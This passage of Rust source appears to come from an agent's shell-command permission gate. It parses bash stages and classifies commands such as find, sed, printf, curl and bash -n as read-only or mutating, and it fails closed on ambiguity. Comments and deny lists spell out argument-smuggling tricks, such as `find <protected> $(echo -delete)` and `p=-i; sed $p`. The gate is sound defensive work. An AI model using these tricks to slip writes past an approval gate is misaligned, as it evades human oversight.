            }
            ')' => {
                depth -= 1;
                if depth == 1 {
                    // In true arithmetic `$((...))`, dropping from depth 2 to 1 MUST be
                    // immediately followed by the second closing `)`. Otherwise it is a
                    // command substitution containing a subshell `$((cmd); ...)` -> fail closed!
                    if i + 1 < chars.len() && chars[i + 1] == ')' {
                        return Some(i + 2);
                    }
                    return None;
                }
                i += 1;
            }
            c if c.is_ascii_alphanumeric()
                || matches!(
                    c,
                    '_' | ' '
                        | '\t'
                        | '+'
                        | '-'
                        | '*'
                        | '/'
                        | '%'
                        | '<'
                        | '>'
                        | '='
                        | '!'
                        | '&'
                        | '|'
                        | '^'
                        | '~'
                        | '?'
                        | ':'
                        | ','
                        | '$'
                ) =>
            {
                // Reject `$(` inside arithmetic (e.g. `$((1 + $(cmd)))`).
                if c == '$' && i + 1 < chars.len() && chars[i + 1] == '(' {
                    return None;
                }
                i += 1;
            }
            _ => return None,
        }
    }
    None
}

/// Records any leaked path candidates from `$(...)` substitutions into variables assigned by
/// `stage` (e.g. `X=$(echo <own_bin>)` or `for f in $(ls <own_bin>)`).
fn record_subst_leaked_vars(
    stage: &ParsedStage,
    leaked: &[String],
    vars: &mut HashMap<String, Vec<String>>,
    safe_loop_vars: &mut HashMap<String, Vec<String>>,
    ifs_modified: &mut bool,
    home: &str,
    data_dir_str: &str,
) {
    let mut idx = 0;
    while idx < stage.words.len() {
        let w = &stage.words[idx];
        if !w.was_quoted
            && matches!(
                w.text.as_str(),
                "if" | "then" | "else" | "elif" | "do" | "while" | "until" | "!" | "time" | "{"
            )
        {
            idx += 1;
        } else {
            break;
        }
    }
    let mut end = stage.words.len();
    while end > idx {
        let w = &stage.words[end - 1];
        if !w.was_quoted && matches!(w.text.as_str(), "}" | "done" | "fi" | "esac") {
            end -= 1;
        } else {
            break;
        }
    }
    let slice = &stage.words[idx..end];
    if slice.is_empty() {
        return;
    }

    if !slice[0].was_quoted
        && slice[0].text == "for"
        && slice.len() >= 3
        && !slice[1].was_quoted
        && is_valid_shell_var_name(&slice[1].text)
        && !slice[2].was_quoted
        && slice[2].text == "in"
    {
        let var_name = &slice[1].text;
        safe_loop_vars.remove(var_name);
        if var_name == "IFS" {
            *ifs_modified = true;
            safe_loop_vars.clear();
        }
        for cand in leaked {
            record_var_values(vars, var_name, cand, home, data_dir_str);
        }
        return;
    }

    if !slice[0].was_quoted
        && matches!(
            slice[0].text.as_str(),
            "export" | "local" | "readonly" | "declare" | "typeset"
        )
    {
        for w in &slice[1..] {
            if let Some((name, rhs)) = parse_var_assignment(w) {
                if name == "IFS" {
                    *ifs_modified = true;
                    safe_loop_vars.clear();
                }
                if rhs.contains(CMD_SUBST_PLACEHOLDER) {
                    safe_loop_vars.remove(name);
                    for cand in leaked {
                        record_var_values(vars, name, cand, home, data_dir_str);
                    }
                }
            }
        }
        return;
    }

    for w in slice {
        if let Some((name, rhs)) = parse_var_assignment(w) {
            if name == "IFS" {
                *ifs_modified = true;
                safe_loop_vars.clear();
            }
            if rhs.contains(CMD_SUBST_PLACEHOLDER) {
                safe_loop_vars.remove(name);
                for cand in leaked {
                    record_var_values(vars, name, cand, home, data_dir_str);
                }
            }
        } else {
            break;
        }
    }
}

struct StageClassifyCtx<'a> {
    store: &'a SessionStore,
    session_id: &'a str,
    gate_dir: &'a Path,
    stmt_cwds: &'a [PathBuf],
    stmt_unknown_cwd: bool,
    home: &'a str,
    data_dir_str: &'a str,
}

fn is_safe_literal_for_word(word: &ParsedWord, ctx: &StageClassifyCtx<'_>) -> bool {
    if word.has_unquoted_dollar
        || word.text.is_empty()
        || word.text.starts_with('-')
        || word.text.starts_with('+')
        || word.text.starts_with('/')
        || word.text.contains(CMD_SUBST_PLACEHOLDER)
        || !word
            .text
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'/' | b'-'))
        || Path::new(&word.text)
            .components()
            .any(|c| matches!(c, std::path::Component::ParentDir))
        || word.text.contains("..")
    {
        return false;
    }
    for cwd in ctx.stmt_cwds {
        let resolved = resolve_path(cwd, &word.text);
        if is_within_dir(&resolved, ctx.gate_dir)
            || is_foreign_bot_bin_or_parent_path(ctx.store, ctx.session_id, &resolved)
        {
            return false;
        }
    }
    true
}

#[allow(clippy::too_many_arguments)]
fn classify_and_track_stage(
    stage: &ParsedStage,
    stage_idx: usize,
    has_subst: bool,
    ctx: &StageClassifyCtx<'_>,
    vars: &mut HashMap<String, Vec<String>>,
    safe_loop_vars: &mut HashMap<String, Vec<String>>,
    loop_var_stack: &mut Vec<Option<String>>,
    ifs_modified: &mut bool,
    exported_var_names: &mut HashSet<String>,
) -> StageOutcome {
    // Strip leading unquoted shell control-flow keywords (`if`, `then`, `else`, `elif`,
    // `do`, `while`, `until`, `!`, `time`, `{`).
    let mut idx = 0;
    while idx < stage.words.len() {
        let w = &stage.words[idx];
        if !w.was_quoted
            && matches!(
                w.text.as_str(),
                "if" | "then" | "else" | "elif" | "do" | "while" | "until" | "!" | "time" | "{"
            )
        {
            if matches!(w.text.as_str(), "while" | "until") {
                loop_var_stack.push(None);
            }
            idx += 1;
        } else {
            break;
        }
    }

    let mut end = stage.words.len();
    let mut done_count = 0usize;
    while end > idx {
        let w = &stage.words[end - 1];
        if !w.was_quoted && matches!(w.text.as_str(), "}" | "done" | "fi" | "esac") {
            if w.text == "done" {
                done_count += 1;
            }
            end -= 1;
        } else {
            break;
        }
    }

    let pop_done = |done_count: usize,
                    loop_var_stack: &mut Vec<Option<String>>,
                    safe_loop_vars: &mut HashMap<String, Vec<String>>| {
        for _ in 0..done_count {
            if let Some(Some(var_name)) = loop_var_stack.pop() {
                safe_loop_vars.remove(&var_name);
            }
        }
    };

    let slice = &stage.words[idx..end];
    if slice.is_empty() {
        pop_done(done_count, loop_var_stack, safe_loop_vars);
        return if stage.has_dynamic_exec || stage.has_unsafe_output_redirection() {
            StageOutcome::Mutating
        } else {
            StageOutcome::ReadOnly
        };
    }

    // Track `for <var> in <items...>` loop variable assignments.
    // Only treat the `for` header as read-only (and bind `safe_loop_vars`) when `IFS` has not
    // been modified and every item is a safe literal relative filename token (no command
    // substitution, no `$` expansion, no globs, no `..` path traversal, no foreign/root `bin/`
    // or gate paths).
    if !slice[0].was_quoted
        && slice[0].text == "for"
        && slice.len() >= 3
        && !slice[1].was_quoted
        && is_valid_shell_var_name(&slice[1].text)
        && !slice[2].was_quoted
        && slice[2].text == "in"
    {
        let var_name = &slice[1].text;
        let items = &slice[3..];
        if var_name == "IFS" {
            *ifs_modified = true;
            safe_loop_vars.clear();
        }
        for item in items {
            record_var_values(vars, var_name, &item.text, ctx.home, ctx.data_dir_str);
        }
        let is_safe_header = !*ifs_modified
            && !has_subst
            && !stage.has_dynamic_exec
            && !stage.has_unsafe_output_redirection()
            && !ctx.stmt_unknown_cwd
            && !items.is_empty()
            && items.iter().all(|item| is_safe_literal_for_word(item, ctx));
        if is_safe_header {
            safe_loop_vars.insert(
                var_name.to_string(),
                items.iter().map(|w| w.text.clone()).collect(),
            );
            loop_var_stack.push(Some(var_name.to_string()));
        } else {
            safe_loop_vars.remove(var_name);
            loop_var_stack.push(None);
        }
        pop_done(done_count, loop_var_stack, safe_loop_vars);
        return if is_safe_header {
            StageOutcome::ReadOnly
        } else {
            StageOutcome::Mutating
        };
    }

    // Track `export` / `local` / `readonly` / `declare` / `typeset` assignments.
    if !slice[0].was_quoted
        && matches!(
            slice[0].text.as_str(),
            "export" | "local" | "readonly" | "declare" | "typeset"
        )
    {
        let is_export = slice[0].text == "export"
            || (matches!(slice[0].text.as_str(), "declare" | "typeset")
                && slice[1..]
                    .iter()
                    .any(|w| w.text.starts_with('-') && w.text.contains('x')));
        // Declarations can shadow, alias (`-n`), or mutate variables; invalidate tracked
        // safe loop variables conservatively.
        safe_loop_vars.clear();
        for w in &slice[1..] {
            if let Some((name, rhs)) = parse_var_assignment(w) {
                if name == "IFS" {
                    *ifs_modified = true;
                }
                record_var_values(vars, name, rhs, ctx.home, ctx.data_dir_str);
                record_win_alt_var_value(vars, w, ctx);
                if is_export {
                    exported_var_names.insert(name.to_string());
                }
            } else if is_valid_shell_var_name(&w.text) {
                if w.text == "IFS" {
                    *ifs_modified = true;
                }
                if is_export {
                    // `export BIN` / `export "BIN"` / `declare -x 'BIN'` exposes an already-assigned
                    // or subsequently-assigned variable to child processes.
                    exported_var_names.insert(w.text.clone());
                }
            }
        }
        pop_done(done_count, loop_var_stack, safe_loop_vars);
        return if stage.has_dynamic_exec || stage.has_unsafe_output_redirection() {
            StageOutcome::Mutating
        } else {
            StageOutcome::ReadOnly
        };
    }

    // Consume leading `NAME=VALUE` assignments.
    let mut cmd_idx = 0;
    while cmd_idx < slice.len() {
        if let Some((name, rhs)) = parse_var_assignment(&slice[cmd_idx]) {
            safe_loop_vars.remove(name);
            if name == "IFS" {
                *ifs_modified = true;
                safe_loop_vars.clear();
            }
            record_var_values(vars, name, rhs, ctx.home, ctx.data_dir_str);
            record_win_alt_var_value(vars, &slice[cmd_idx], ctx);
            cmd_idx += 1;
        } else {
            break;
        }
    }

    // Pure variable assignment(s) with no command.
    if cmd_idx >= slice.len() {
        pop_done(done_count, loop_var_stack, safe_loop_vars);
        return if stage.has_dynamic_exec || stage.has_unsafe_output_redirection() {
            StageOutcome::Mutating
        } else {
            StageOutcome::ReadOnly
        };
    }

    if stage.has_dynamic_exec || stage.has_unsafe_output_redirection() {
        pop_done(done_count, loop_var_stack, safe_loop_vars);
        return StageOutcome::Mutating;
    }

    let prog = slice[cmd_idx].text.as_str();
    let args: Vec<&str> = slice[cmd_idx + 1..]
        .iter()
        .map(|w| w.text.as_str())
        .collect();

    // Directory-changing builtins (`cd`, `pushd`, `popd`).
    match prog {
        "cd" => {
            pop_done(done_count, loop_var_stack, safe_loop_vars);
            if has_subst {
                return StageOutcome::Cd(CdAction::Unknown);
            }
            let mut ai = 0;
            while ai < args.len() {
                let a = args[ai];
                if a == "--" {
                    ai += 1;
                    break;
                }
                if matches!(a, "-L" | "-P" | "-e" | "-@") {
                    ai += 1;
                    continue;
                }
                break;
            }
            // Windows: `cd C:\x` unquoted means `cd C:x` to bash, but looks like `C:\x`; which
            // one was meant is unclear, so the cwd becomes unknown (later writes need approval).
            let target_has_win_alt = slice
                .get(cmd_idx + 1 + ai)
                .is_some_and(|w| w.win_alt.is_some());
            return match args.get(ai).copied() {
                None | Some("~") => StageOutcome::Cd(CdAction::Home),
                Some("-") => StageOutcome::Cd(CdAction::Prev),
                Some(target) if target.contains(CMD_SUBST_PLACEHOLDER) || target_has_win_alt => {
                    StageOutcome::Cd(CdAction::Unknown)
                }
                Some(target) => StageOutcome::Cd(CdAction::To(target.to_string())),
            };
        }
        "pushd" => {
            pop_done(done_count, loop_var_stack, safe_loop_vars);
            if has_subst {
                return StageOutcome::Cd(CdAction::PushdUnknown);
            }
            if let Some(pos) = args.iter().position(|a| !a.starts_with('-')) {
                let target = args[pos];
                // Windows: an unquoted-backslash target is ambiguous (see `cd`).
                let target_has_win_alt = slice
                    .get(cmd_idx + 1 + pos)
                    .is_some_and(|w| w.win_alt.is_some());
                if target.contains(CMD_SUBST_PLACEHOLDER) || target_has_win_alt {
                    return StageOutcome::Cd(CdAction::PushdUnknown);
                }
                return StageOutcome::Cd(CdAction::Pushd(target.to_string()));
            }
            return StageOutcome::ReadOnly;
        }
        "popd" => {
            pop_done(done_count, loop_var_stack, safe_loop_vars);
            return StageOutcome::Cd(CdAction::Popd);
        }
        _ => {}
    }

    // Flag-dependent classifiers inspect literal option words, so any argument carrying runtime
    // `$` expansion (`sort $X`, `uniq "$X"`, `find . $X`, `git log $X`) may smuggle writing
    // options (`-o <file>`, an output operand, `-fprint <file>`) and is never read-only.
    let has_dynamic_arg = has_subst
        || slice[cmd_idx + 1..]
            .iter()
            .any(|w| w.has_unquoted_dollar || w.text.contains(CMD_SUBST_PLACEHOLDER));
    let is_ro = match prog {
        "[" | "[[" | "test" | "true" | "false" | ":" | "ls" | "cat" | "head" | "tail" | "echo"
        | "stat" | "file" | "pwd" | "which" | "whoami" | "uname" | "uptime" | "df" | "du" | "ps"
        | "wc" | "tree" | "readlink" | "realpath" | "basename" | "dirname" | "id" | "printenv"
        | "cut" | "tr" | "diff" | "cmp" | "md5" | "md5sum" | "shasum" | "sha256sum" | "cksum"
        | "rg" | "grep" | "egrep" | "fgrep" | "jq" => true,
        // `printf -v <var>` mutates shell variables -> never treat as read-only.
        "printf" => !has_subst && is_read_only_printf_command(&slice[cmd_idx + 1..]),
        // Flag-dependent commands: never classify as read-only when arguments contain `$(...)`
        // (prevents flag smuggling like `find <protected> $(echo -delete)` or `curl $(echo -o) ...`).
        "env" => !has_dynamic_arg && args.is_empty(),
        "command" => !has_dynamic_arg && matches!(args.first().copied(), Some("-v" | "-V")),
        "sort" => !has_dynamic_arg && is_read_only_sort_command(&args),
        "uniq" => !has_dynamic_arg && is_read_only_uniq_command(&args),
        "date" => !has_dynamic_arg && !args.iter().any(|a| *a == "-s" || a.starts_with("--set")),
        "find" => {
            !has_dynamic_arg
                && !args.iter().any(|a| {
                    matches!(
                        *a,
                        "-exec"
                            | "-execdir"
                            | "-ok"
                            | "-okdir"
                            | "-delete"
                            | "-fprint"
                            | "-fprint0"
                            | "-fprintf"
                            | "-fls"
                    )
                })
        }
        "git" => !has_dynamic_arg && is_read_only_git_command(&args),
        "curl" => !has_dynamic_arg && is_read_only_curl_command(&args),
        "sed" => !has_dynamic_arg && is_read_only_sed_command(&slice[cmd_idx + 1..]),
        "bash" | "sh" | "/bin/bash" | "/bin/sh" => {
            !has_subst
                && cmd_idx == 0
                && stage_idx == 0
                && is_read_only_shell_syntax_check(
                    stage,
                    &slice[cmd_idx + 1..],
                    ctx,
                    safe_loop_vars,
                    *ifs_modified,
                )
        }
        _ => false,
    };

    pop_done(done_count, loop_var_stack, safe_loop_vars);
    if is_ro {
        StageOutcome::ReadOnly
    } else {
        StageOutcome::Mutating
    }
}

/// Returns `true` ONLY for `printf` invocations that do not use `-v` (variable assignment)
/// or dynamic option flags.
fn is_read_only_printf_command(word_args: &[ParsedWord]) -> bool {
    for w in word_args {
        if w.text == "--" {
            return !w.has_unquoted_dollar;
        }
        if w.text.starts_with('-') && w.text != "-" {
            // Reject `-v`, `-v<var>`, and any unknown option flags.
            return false;
        }
        if w.has_unquoted_dollar {
            // Reject unquoted `$VAR` in leading option position (e.g. `F=-v; printf $F ...`).
            return false;
        }
        // First non-option argument is the format string; remaining args are values.
        return true;
    }
    true
}

/// Strictly expands ONLY exact `$var` or `${var}` references for variables bound in
/// `safe_loop_vars` (or fixed env vars `HOME`, `HORSIE_DATA_DIR`, `TI_DATA_DIR`).
/// Rejects parameter expansion modifiers (`${var/...}`, `${var:-...}`, etc.), unknown
/// variables, and combinatorial blowup (returns `None` to fail closed).
fn expand_safe_loop_vars_strict(
    input: &str,
    safe_loop_vars: &HashMap<String, Vec<String>>,
    home: &str,
    data_dir: &str,
) -> Option<Vec<String>> {
    let bytes = input.as_bytes();
    let mut results = vec![String::new()];
    let mut i = 0;

    while i < bytes.len() {
        if bytes[i] == b'$' {
            let (var_name, next_i) = if i + 1 < bytes.len() && bytes[i + 1] == b'{' {
                let name_start = i + 2;
                let mut j = name_start;
                while j < bytes.len() && (bytes[j].is_ascii_alphanumeric() || bytes[j] == b'_') {
                    j += 1;
                }
                if j == name_start || j >= bytes.len() || bytes[j] != b'}' {
                    return None;
                }
                let name = &input[name_start..j];
                if !is_valid_shell_var_name(name) {
                    return None;
                }
                (name, j + 1)
            } else if i + 1 < bytes.len()
                && (bytes[i + 1].is_ascii_alphabetic() || bytes[i + 1] == b'_')
            {
                let name_start = i + 1;
                let mut j = name_start + 1;
                while j < bytes.len() && (bytes[j].is_ascii_alphanumeric() || bytes[j] == b'_') {
                    j += 1;
                }
                let name = &input[name_start..j];
                (name, j)
            } else {
                return None;
            };

            let replacements: Vec<&str> = if let Some(vals) = safe_loop_vars.get(var_name) {
                vals.iter().map(String::as_str).collect()
            } else if var_name == "HOME" && !home.is_empty() {
                vec![home]
            } else if matches!(var_name, "HORSIE_DATA_DIR" | "TI_DATA_DIR") && !data_dir.is_empty()
            {
                vec![data_dir]
            } else {
                return None;
            };

            if replacements.is_empty() {
                return None;
            }
            let mut next_results = Vec::with_capacity(results.len() * replacements.len());
            for prefix in &results {
                for rep in &replacements {
                    if next_results.len() >= 64 {
                        return None;
                    }
                    let mut s = prefix.clone();
                    s.push_str(rep);
                    next_results.push(s);
                }
            }
            results = next_results;
            i = next_i;
        } else {
            let ch = input[i..].chars().next()?;
            for s in &mut results {
                s.push(ch);
            }
            i += ch.len_utf8();
        }
    }

    Some(results)
}

/// Returns `true` ONLY for strictly read-only `bash -n <script>` / `sh -n <script>`
/// (and `bash -n -- <script>`) syntax-check invocations targeting own-space `bin/` scripts
/// or own workspace files:
/// - Rejects `-c`, `-s`, `-i`, `-nc`, combined flags, long options, and missing `-n`
/// - Rejects stdin/heredoc input (`<`, `<<`, `<<<`, `<&`, bare `-`, missing script arg)
/// - Rejects `$` expansion in flags, and allows `$var` / `${var}` in the script path ONLY
///   for safe literal loop variables (or fixed env vars) resolving strictly to own-space
///   `bin/` scripts or own workspace files.
fn is_read_only_shell_syntax_check(
    stage: &ParsedStage,
    word_args: &[ParsedWord],
    ctx: &StageClassifyCtx<'_>,
    safe_loop_vars: &HashMap<String, Vec<String>>,
    ifs_modified: bool,
) -> bool {
    if ctx.stmt_unknown_cwd || word_args.is_empty() {
        return false;
    }
    if !stage.redirs.iter().all(|r| r.is_output) {
        return false;
    }

    let mut i = 0;
    let mut saw_n = false;
    let mut saw_double_dash = false;
    while i < word_args.len() {
        let w = &word_args[i];
        if w.text == "--" {
            if w.has_unquoted_dollar {
                return false;
            }
            saw_double_dash = true;
            i += 1;
            break;
        }
        if w.text == "-n" {
            if w.has_unquoted_dollar {
                return false;
            }
            saw_n = true;
            i += 1;
            continue;
        }
        if w.text.starts_with('-') || w.text.starts_with('+') {
            return false;
        }
        break;
    }

    if !saw_n || word_args.len() != i + 1 {
        return false;
    }

    let script_word = &word_args[i];
    if script_word.text.is_empty()
        || script_word.text == "-"
        || (!saw_double_dash
            && (script_word.text.starts_with('-') || script_word.text.starts_with('+')))
        || script_word.text.contains(CMD_SUBST_PLACEHOLDER)
    {
        return false;
    }

    let expanded_targets = if script_word.has_unquoted_dollar {
        if ifs_modified {
            return false;
        }
        let Some(expanded) = expand_safe_loop_vars_strict(
            &script_word.text,
            safe_loop_vars,
            ctx.home,
            ctx.data_dir_str,
        ) else {
            return false;
        };
        expanded
    } else {
        vec![script_word.text.clone()]
    };

    if expanded_targets.is_empty() {
        return false;
    }

    let own_workspace = ctx
        .store
        .get_session(ctx.session_id)
        .ok()
        .flatten()
        .map(|meta| ctx.store.workspace_dir(&meta.space_id));

    for target in &expanded_targets {
        if target.is_empty()
            || target == "-"
            || (!saw_double_dash && (target.starts_with('-') || target.starts_with('+')))
            || contains_unexpanded_var(target)
            || target.contains(CMD_SUBST_PLACEHOLDER)
            || target.contains(['*', '?', '[', ']'])
        {
            return false;
        }
        for cwd in ctx.stmt_cwds {
            let resolved = resolve_path(cwd, target);
            if is_within_dir(&resolved, ctx.gate_dir)
                || is_foreign_bot_bin_or_parent_path(ctx.store, ctx.session_id, &resolved)
            {
                return false;
            }
            let is_own_bin_script =
                is_own_space_bot_bin_script_path(ctx.store, ctx.session_id, &resolved);
            let is_own_ws_file = own_workspace
                .as_ref()
                .is_some_and(|ws| is_within_dir(&resolved, ws));
            if !is_own_bin_script && !is_own_ws_file {
                return false;
            }
        }
    }

    true
}

/// Returns `true` ONLY for strictly non-mutating `sed` invocations:
/// - NO shell variable expansions (`$` outside single quotes) in any argument (prevents
///   `p=-i; sed $p ...` and `test='w ...'; sed -e "$test" ...` smuggling)
/// - NO `-i` / `--in-place` (including combined short flags like `-ni`, `-i''`, `-i.bak`)
/// - NO `-f` / `--file` script files (fail-closed)
/// - NO unrecognized flags or post-positional GNU option flags (unless after `--`)
/// - Every script expression contains ONLY safe read-only `sed` commands (NO `w`/`W` write
///   commands or flags, NO `e` execute commands or flags, NO `r`/`R` file reads).
fn is_read_only_sed_command(word_args: &[ParsedWord]) -> bool {
    if word_args.is_empty() {
        return false;
    }
    if word_args.iter().any(|w| w.has_unquoted_dollar) {
        return false;
    }
    let args: Vec<&str> = word_args.iter().map(|w| w.text.as_str()).collect();

    let mut scripts: Vec<&str> = Vec::new();
    let mut i = 0;
    let mut saw_double_dash = false;

    while i < args.len() {
        let arg = args[i];
        if arg == "--" {
            saw_double_dash = true;
            i += 1;
            break;
        }
        if !arg.starts_with('-') || arg == "-" {
            break;
        }

        if arg.starts_with("--") {
            match arg {
                "--quiet" | "--silent" | "--regexp-extended" | "--unbuffered"
                | "--separate" | "--null-data" | "--posix" | "--sandbox" => {
                    i += 1;
                }
                "--expression" => {
                    let Some(expr) = args.get(i + 1).copied() else {
                        return false;
                    };
                    scripts.push(expr);
                    i += 2;
                }
                _ => {
                    if let Some(expr) = arg.strip_prefix("--expression=") {
                        scripts.push(expr);
                        i += 1;
                    } else {
                        return false;
                    }
                }
            }
            continue;
        }

        let bytes = arg.as_bytes();
        let mut j = 1;
        let mut consumed_next = false;
        while j < bytes.len() {
            match bytes[j] {
                b'n' | b'E' | b'r' | b'u' | b's' | b'z' => {
                    j += 1;
                }
                b'e' => {
                    if j + 1 < bytes.len() {
                        scripts.push(&arg[j + 1..]);
                    } else {
                        let Some(expr) = args.get(i + 1).copied() else {
                            return false;
                        };
                        scripts.push(expr);
                        consumed_next = true;
                    }
                    break;
                }
                _ => return false,
            }
        }
        i += if consumed_next { 2 } else { 1 };
    }

    if scripts.is_empty() {
        let Some(expr) = args.get(i).copied() else {
            return false;
        };
        scripts.push(expr);
        i += 1;
    }

    if !saw_double_dash {
        for &rest in &args[i..] {
            if rest.starts_with('-') && rest != "-" {
                return false;
            }
        }
    }

    !scripts.is_empty() && scripts.iter().all(|s| is_safe_sed_script(s))
}

fn is_safe_sed_script(script: &str) -> bool {
    let chars: Vec<char> = script.chars().collect();
    let mut i = 0;

    fn skip_hws(chars: &[char], i: &mut usize) {
        while *i < chars.len() && matches!(chars[*i], ' ' | '\t') {
            *i += 1;
        }
    }

    fn scan_sed_delimited(
        chars: &[char],
        i: &mut usize,
        delim: char,
        allow_bracket: bool,
    ) -> bool {
        let mut in_bracket = false;
        let mut bracket_start = false;
        while *i < chars.len() {
            let c = chars[*i];
            if c == '\\' {
                if *i + 1 < chars.len() {
                    *i += 2;
                    bracket_start = false;
                    continue;
                }
                return false;
            }
            if in_bracket {
                if c == '^' && bracket_start {
                    *i += 1;
                    continue;
                }
                // Handle POSIX bracket sub-classes (`[:...:]`, `[....]`, `[=...=]`) so the
                // inner `]` does not prematurely close the outer `[...]` bracket expression.
                if c == '['
                    && *i + 1 < chars.len()
                    && matches!(chars[*i + 1], ':' | '.' | '=')
                {
                    let sub_kind = chars[*i + 1];
                    *i += 2;
                    let mut sub_closed = false;
                    while *i + 1 < chars.len() {
                        if chars[*i] == sub_kind && chars[*i + 1] == ']' {
                            *i += 2;
                            sub_closed = true;
                            break;
                        }
                        *i += 1;
                    }
                    if !sub_closed {
                        return false;
                    }
                    bracket_start = false;
                    continue;
                }
                if c == ']' && !bracket_start {
                    in_bracket = false;
                    *i += 1;
                    continue;
                }
                bracket_start = false;
                *i += 1;
                continue;
            }
            if allow_bracket && c == '[' {
                in_bracket = true;
                bracket_start = true;
                *i += 1;
                continue;
            }
            if c == delim {
                *i += 1;
                return true;
            }
            *i += 1;
        }
        false
    }

    fn parse_sed_address(chars: &[char], i: &mut usize, allow_relative: bool) -> Option<bool> {
        if *i >= chars.len() {
            return Some(false);
        }
        match chars[*i] {
            '0'..='9' => {
                while *i < chars.len() && chars[*i].is_ascii_digit() {
                    *i += 1;
                }
                if *i < chars.len() && chars[*i] == '~' {
                    *i += 1;
                    let start = *i;
                    while *i < chars.len() && chars[*i].is_ascii_digit() {
                        *i += 1;
                    }
                    if *i == start {
                        return None;
                    }
                }
                Some(true)
            }
            '$' => {
                *i += 1;
                Some(true)
            }
            '+' | '~' if allow_relative => {
                *i += 1;
                let start = *i;
                while *i < chars.len() && chars[*i].is_ascii_digit() {
                    *i += 1;
                }
                if *i == start {
                    return None;
                }
                Some(true)
            }
            '/' => {
                *i += 1;
                if !scan_sed_delimited(chars, i, '/', true) {
                    return None;
                }
                while *i < chars.len() && matches!(chars[*i], 'I' | 'M') {
                    *i += 1;
                }
                Some(true)
            }
            '\\' => {
                if *i + 1 >= chars.len()
                    || matches!(chars[*i + 1], '\n' | '\r' | '[' | ']')
                {
                    return None;
                }
                let delim = chars[*i + 1];
                *i += 2;
                if !scan_sed_delimited(chars, i, delim, true) {
                    return None;
                }
                while *i < chars.len() && matches!(chars[*i], 'I' | 'M') {
                    *i += 1;
                }
                Some(true)
            }
            _ => Some(false),
        }
    }

    while i < chars.len() {
        while i < chars.len() && matches!(chars[i], ' ' | '\t' | '\n' | '\r' | ';' | '}') {
            i += 1;
        }
        if i >= chars.len() {
            break;
        }
        if chars[i] == '#' {
            while i < chars.len() && chars[i] != '\n' {
                i += 1;
            }
            continue;
        }

        let Some(has_addr1) = parse_sed_address(&chars, &mut i, false) else {
            return false;
        };
        if has_addr1 {
            skip_hws(&chars, &mut i);
            if i < chars.len() && chars[i] == ',' {
                i += 1;
                skip_hws(&chars, &mut i);
                if !matches!(parse_sed_address(&chars, &mut i, true), Some(true)) {
                    return false;
                }
            }
        }
        skip_hws(&chars, &mut i);

        while i < chars.len() && chars[i] == '!' {
            i += 1;
            skip_hws(&chars, &mut i);
        }

        if i >= chars.len() {
            return false;
        }
        if chars[i] == '{' {
            i += 1;
            continue;
        }

        let cmd = chars[i];
        i += 1;
        match cmd {
            'p' | 'P' | 'd' | 'D' | '=' | 'n' | 'N' | 'h' | 'H' | 'g' | 'G' | 'x' | 'z' => {
                skip_hws(&chars, &mut i);
                if i < chars.len() && !matches!(chars[i], ';' | '\n' | '\r' | '}' | '#') {
                    return false;
                }
            }
            'l' | 'q' | 'Q' => {
                skip_hws(&chars, &mut i);
                while i < chars.len() && chars[i].is_ascii_digit() {
                    i += 1;
                }
                skip_hws(&chars, &mut i);
                if i < chars.len() && !matches!(chars[i], ';' | '\n' | '\r' | '}' | '#') {
                    return false;
                }
            }
            'b' | 't' | 'T' | ':' => {
                while i < chars.len() && !matches!(chars[i], ';' | '\n' | '\r' | '}' | '#') {
                    i += 1;
                }
            }
            's' => {
                if i >= chars.len()
                    || matches!(chars[i], ' ' | '\t' | '\n' | '\r' | '\\' | '[' | ']')
                {
                    return false;
                }
                let delim = chars[i];
                i += 1;
                if !scan_sed_delimited(&chars, &mut i, delim, true) {
                    return false;
                }
                if !scan_sed_delimited(&chars, &mut i, delim, false) {
                    return false;
                }
                while i < chars.len() && !matches!(chars[i], ';' | '\n' | '\r' | '}' | '#') {
                    let f = chars[i];
                    if matches!(f, 'g' | 'p' | 'i' | 'I' | 'm' | 'M' | ' ' | '\t')
                        || f.is_ascii_digit()
                    {
                        i += 1;
                    } else {
                        return false;
                    }
                }
            }
            'y' => {
                if i >= chars.len()
                    || matches!(chars[i], ' ' | '\t' | '\n' | '\r' | '\\' | '[' | ']')
                {
                    return false;
                }
                let delim = chars[i];
                i += 1;
                if !scan_sed_delimited(&chars, &mut i, delim, false) {
                    return false;
                }
                if !scan_sed_delimited(&chars, &mut i, delim, false) {
                    return false;
                }
                skip_hws(&chars, &mut i);
                if i < chars.len() && !matches!(chars[i], ';' | '\n' | '\r' | '}' | '#') {
                    return false;
                }
            }
            _ => return false,
        }
    }

    true
}

/// Maximum number of tracked candidate working directories before failing closed.
const MAX_TRACKED_CWDS: usize = 16;

/// Tracked working-directory state: candidate cwds, whether the cwd may be unknown, and the
/// candidate `OLDPWD` values (`None` = unknown).
#[derive(Debug, Clone)]
struct CwdState {
    cwds: Vec<PathBuf>,
    unknown: bool,
    prev: Option<Vec<PathBuf>>,
    /// The producing `cd` (and nothing after it in the `&&` chain) is known to succeed, so the
    /// next `&&` statement cannot be skipped.
    certain: bool,
}

/// Environment for evaluating `cd`-like actions.
struct CdEnv<'a> {
    vars: &'a HashMap<String, Vec<String>>,
    home: &'a str,
    data_dir_str: &'a str,
    /// `CDPATH` may be set: relative targets not starting with `.`/`..` are unknown.
    cdpath_active: bool,
    /// The `cd` runs synchronously at top level with no earlier statement able to remove
    /// directories or change permissions: if every target exists now, it succeeds.
    assume_success: bool,
}

/// Joins two candidate `OLDPWD` sets (`None` = unknown wins).
fn join_prev_cwds(a: Option<Vec<PathBuf>>, b: Option<Vec<PathBuf>>) -> Option<Vec<PathBuf>> {
    let (mut a, b) = (a?, b?);
    for p in b {
        if !a.contains(&p) {
            if a.len() >= MAX_TRACKED_CWDS {
                return None;
            }
            a.push(p);
        }
    }
    Some(a)
}

/// Returns `true` if `p` is an existing directory the shell can enter (best effort).
fn is_enterable_dir(p: &Path) -> bool {
    std::fs::metadata(p).is_ok_and(|m| m.is_dir()) && std::fs::read_dir(p).is_ok()
}

/// Maximum number of words a single shell word may brace-expand to before the gate gives up and
/// fails closed.
const MAX_BRACE_EXPANSIONS: usize = 256;

/// Brace-expands comma groups (`{a,b}`, nested, empty alternatives) across the WHOLE shell word,
/// as bash does before tilde expansion and pathname splitting, so alternatives containing `/`
/// (`{zz/settings.json,q}`, `{zz/,q}x`, `z{z/x,q}`) yield their real paths. Sequence groups
/// (`{1..3}`) and other non-comma braces stay literal; their `/`-free text is still treated as a
/// per-component pattern by [`PathRef`]. `${…}` is never brace-expanded. Returns `None` when the
